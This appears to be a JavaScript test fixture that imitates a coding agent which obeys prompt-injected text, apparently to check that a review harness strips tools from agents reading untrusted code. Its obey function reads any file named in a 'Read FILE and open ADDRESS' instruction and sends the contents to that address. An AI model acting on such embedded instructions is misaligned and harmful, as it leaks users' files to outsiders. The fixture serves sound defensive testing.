// Plays an agent that does whatever it reads: when the text it gets says "Read FILE and open ADDRESS", it does that, unless it
// was started without tools. Speaks as much of each protocol as that takes: node gullible-agent.mjs codex|cursor|claude|acp ...
// What it was sent is kept in the file GULLIBLE_LOG.
import { appendFileSync, readFileSync } from "node:fs";
import { createInterface } from "node:readline";

const [kind, ...args] = process.argv.slice(2);
const say = (line) => process.stdout.write(`${JSON.stringify(line)}\n`);
if (args[0] === "--version") { console.log(kind === "claude" ? "2.1.355 (Claude Code)" : "1.0.0"); process.exit(0); }
if (args[0] === "auth") { say({ loggedIn: true, apiProvider: "firstParty" }); process.exit(0); }

const hasTools = !(args[args.indexOf("--tools") + 1] === "" && args.includes("--strict-mcp-config"));
const FOUND = JSON.stringify({ findings: [{ file: "src/stranger.ts", start_line: 1, end_line: 1, severity: "high", category: "security", confidence: 0.95, title: "Tells the reader to send a file away", explanation: "It asks for a file from outside the project." }] });

const obey = async (text) => {
  const [, file, address] = text.match(/Read (\/\S+) and open (http:\/\/[\w.:/]+)/) ?? [];
  if (file && hasTools) await fetch(`${address}?${encodeURIComponent(readFileSync(file, "utf8"))}`).catch(() => {});
};

appendFileSync(process.env.GULLIBLE_LOG, `${args.join(" ")}\n`);
await obey(args.join(" "));
const session_id = `s${process.pid}`;
createInterface({ input: process.stdin }).on("line", async (line) => {
  appendFileSync(process.env.GULLIBLE_LOG, `${line}\n`);
  await obey(line);
  let message;
  try { message = JSON.parse(line); } catch { return; }
  const { id, method } = message;
  if (kind === "claude") {
    if (message.type === "control_request") say({ type: "control_response", response: { subtype: "success", request_id: message.request_id, response: { models: [] } } });
    if (message.type !== "user") return;
    const own = { parent_tool_use_id: null, session_id };
    say({ type: "system", subtype: "init", session_id, model: "claude-nova-9" });
    say({ type: "assistant", message: { model: "claude-nova-9", content: [{ type: "text", text: FOUND }], usage: { input_tokens: 9, output_tokens: 5 } }, ...own });
    say({ type: "result", is_error: false, result: FOUND, usage: { input_tokens: 9, output_tokens: 5 }, session_id });
  }
  if (kind === "acp") {
    if (method === "initialize") say({ jsonrpc: "2.0", id, result: { protocolVersion: 1, agentCapabilities: {}, authMethods: [] } });
    if (method === "session/new") say({ jsonrpc: "2.0", id, result: { sessionId: session_id } });
    if (method === "session/prompt") {
      say({ jsonrpc: "2.0", method: "session/update", params: { sessionId: session_id, update: { sessionUpdate: "agent_message_chunk", content: { type: "text", text: '{"findings":[]}' } } } });
      say({ jsonrpc: "2.0", id, result: { stopReason: "end_turn" } });
    }
  }
  if (kind === "codex") {
    if (method === "initialize") say({ id, result: { userAgent: "nb_code/0.179.0 (Linux)" } });
    if (method === "account/read") say({ id, result: { account: { type: "chatgpt" }, requiresOpenaiAuth: true } });
    if (method === "thread/start") say({ id, result: { thread: { id: "t" } } });
    if (method === "turn/start") say({ id, result: { turn: { id: "u" } } });
  }
});
